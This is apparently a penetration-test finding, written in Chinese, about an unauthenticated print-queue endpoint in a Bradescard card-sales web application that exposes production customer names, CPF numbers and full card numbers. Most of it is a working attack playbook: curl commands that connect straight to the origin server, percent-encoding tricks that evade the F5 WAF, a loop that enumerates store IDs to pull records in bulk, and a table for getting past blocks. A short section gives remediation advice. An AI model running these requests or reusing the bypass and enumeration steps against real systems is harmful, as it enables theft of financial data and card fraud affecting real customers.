# Bradescard bcpamat /vendas 未授权打印队列（生产客户 PII / 完整 PAN）

> 本条由两次实测合并：finding #1386（单点定性）+ finding #1391（40 次采样规模化验证）。
> 同一端点、同一根因，故合并为一条，不另立条目。

## 1. 指纹与源站
- 应用: 卡提案受理/发卡前端 SPA，路径前缀 `/vendas/`，后端 Oracle PL/SQL（`SP_BUSCAR_POR_CPF_DESMAT` 等存储过程），边缘 F5 BIG-IP ASM（`Server: BigIP`）。
- 源站直连: `--resolve <host>:443:<ORIGIN_IP>`；本机代理必须 `--noproxy '*'`。
- 前端 chunk 的 mock 段（`resposta-real`）明文含真实门店三元组：
  `codOrigemPontoVendaCartao=145`, `codTipoPontoVenda=1`, `nPontoVendaCartao=12101`。
  路径: `https://<host>/vendas/` → html 引用的 `/assets/*.js`（本例 chunk-MCMGDXBA.js，hash 随发版变化，每次重取）。

## 2. 核心请求（零 Cookie / 零 Authorization）

```bash
HOST=bcpamat.example.com
IP=<ORIGIN_IP>
H="$HOST:443:$IP"

# 打印队列：{cdOrigemVendaCartao}/{cdTipoPontoVenda}/{nrPontoVendaCartao}
# 注意：路径段写成 fila%2Dimpressao（%2D = 连字符），用于通过 F5 ASM 的字面量匹配
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/fila%2Dimpressao/buscar/145/1/12101" \
  -w '\n[HTTP %{http_code} %{size_download}B]\n' --max-time 20
```

实测回显形态（PII 已脱敏为占位符，原文见 task#30 证据文件）：

```json
[
  {
    "cdSitucaoCartao": "1",
    "hrInicioProcessoImpressao": 1794600332270,
    "cCpfPssoaCataoPceri": "<CPF 前 9 位>",
    "cCtrlCpfPssoaCataoPceri": "<CPF 2 位校验位>",
    "iPssoaCopltCataoPceri": "<客户全名>",
    "nCtaCataoPceri": "<卡账户号>",
    "iProdtCataoPrcsr": "Casas Bahia Visa Platinum",
    "nCartaoParceria": <16 位卡号 PAN>,
    "nPropostaCartao": <提案号>,
    "cOrigemVenda": 145,
    "cTpoPontoVenda": 1,
    "nPontVenda": 12101,
    "iBandeCatao": "VISA"
  }
]
```

判据：HTTP 200 + JSON 数组 + 上述字段族。`[]`（2 字节）只表示该门店队列为空。

## 2.1 规模化验证：门店三元组可枚举，非单点泄露（finding #1391）

门店三元组是连续整数，顺序枚举终端号即可批量命中。实测脚本（间隔 ≥1.3s，路径段编码过 ASM）：

```bash
for pdv in $(seq 12100 12139); do
  curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
    -o "r_145_1_$pdv.json" \
    -w "145/1/$pdv %{http_code} %{size_download}B\n" \
    "https://$HOST/vendas/fila%2Dimpressao/buscar/145/1/$pdv"
  sleep 1.4
done

# 非空组数与去重卡号
for f in r_*.json; do jq -r '.[].nCartaoParceria' "$f"; done | sort -u | wc -l
```

40 次采样结果（全部零凭证）：

| 三元组 | HTTP | 体积 | 记录数 |
|---|---|---|---|
| 145/1/12101 | 200 | 1043B | 2 |
| 145/1/12103 | 200 | 521B | 1 |
| 145/1/12106 | 200 | 2054B | 4 |
| 145/1/12107 | 200 | 1562B | 3 |
| 145/1/12110 | 200 | 519B | 1 |
| 其余 35 组 | 200 | 2B (`[]`) | 0 |

去重后 **11 个互不相同的 `nCartaoParceria`**，非空率 5/40（≈12%）。

结论：只需枚举门店三元组（完全不需要枚举客户 CPF），就能拿到多批不同客户的记录 —— 这是可规模化批量拖取的生产 PII 数据面，不是单点样本泄露。注意非空率仅约 12%，连试几组返回 `[]` 不能判定失败。

## 3. 提案面联动（用泄露标识继续读生产状态）

```bash
# 按提案号
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/cancelamentoProposta/consultarProposta/<nPropostaCartao>/145"

# 被 ASM 拦（HTTP 403 170B, Server: BigIP, "Request Denied!"）时做单字符 %XX 编码
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/cancelamentoProposta/%63onsultarProposta/<nPropostaCartao>/145"

# 按 CPF（11 位）
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/cancelamentoProposta/%63onsultarPropostaPorCPF/<cpf11>/145"
```

回显：

```json
{"nPpstaCataoPceri": <提案号>, "cSitPpstaCataoPceri": 11,
 "dExpirPpstaCataoPceri": 1794718812000,
 "iProdtCataoPrcsr": "Casas Bahia Visa Platinum",
 "mensagemPartUm": " A proposta ", "mensagemPartDois": " já emitiu um cartão ",
 "exibiMensagem": true, "dataExpirada": false,
 "cdTipoPontoVenda": 1, "nrPontoVenda": 12101, "cdOrigemVenda": 145}
```

`cSitPpstaCataoPceri=11` = 已发卡。据此可确认队列里的记录是真实已授信客户，而非测试数据。

## 4. 失败原因对照

| 现象 | 原因 / 处置 |
|---|---|
| 403, 170B, `Server: BigIP`, "Request Denied!" | F5 ASM 字面量命中；对路径段做 `%XX` —— 打印队列用 `fila%2Dimpressao`，提案面用 `c`→`%63`；保持浏览器 UA、降速 |
| 200 但 2B `[]` | 该门店三元组无队列记录，换编码；不是鉴权问题（实测非空率仅 ≈12%） |
| 500 + `ORA-06550` | 参数签名不匹配的存储过程调用（见第 5 节） |
| 连接超时 / reset | 源站 IP 变更或限流；重新解析，或临时走域名正常边缘 |
| 固定小体积 200、异常 HTML | 未加 `--noproxy '*'`，拿到的是代理页（假阳性第一来源） |

## 5. 同次实测的邻接路线（不要重复投入）

```bash
# 证否：一律 400 + Oracle 错误，仅泄露存储过程名与错误
POST /vendas/acessoAutorizacaoLoginDesmat/buscarPorCpfproposta
{"cpf":"<cpf11>","codOrigemPontoVendaCartao":145,"codTipoPontoVenda":1,"nPontoVendaCartao":12101}
→ 400 {"detail":"Verificar formato do dado","message":"ORA-06550: ... PLS-00306: wrong number or types of
   arguments in call to 'SP_BUSCAR_POR_CPF_DESMAT' ..."}

# 证否：按 CPF 读不到数据
POST /vendas/acessoAutorizacaoLoginDesmat/detalhesPropostaDesmat {"cpf":"<10|12|14 位>"}
→ 200 "[]"；9 位 CPF → 500 Internal Server Error
```

结论：该服务的 PII 读取面在**打印队列**与**提案查询**这两族 GET 上，按 CPF 的 POST 路线参数未还原且不回 PII。

## 6. 价值与处置建议

- 单请求即取到生产客户姓名 + CPF + 完整 16 位 PAN + 账户号 + 提案号；门店三元组连续可枚举，40 次采样即得 11 张不同卡 → 直接可用的金融 PII / 盗刷素材，且具备批量规模。
- 修复要点：`/vendas/*` 的业务端点必须接入操作员身份（当前仅靠门店编码做「参数」，等价于无鉴权）；打印队列接口应对 PAN 做掩码、对 CPF 做脱敏，且限制到已认证收单门店会话；F5 ASM 不能作为唯一控制（单字符编码即可绕过）。
- 取证边界：保留「单门店一次 200 + 字段族 + 一条提案状态 + 少量不同三元组」即可定论，不批量拖库。

## 7. 证据留存

- finding #1386：`/opt/artex/data/tasks/30/i51156/out2.txt`、`out4.txt`
- finding #1391（规模化）：`/opt/artex/data/tasks/30/i51315/scale_results.jsonl`（脱敏样例 `r_145_1_12106.json`）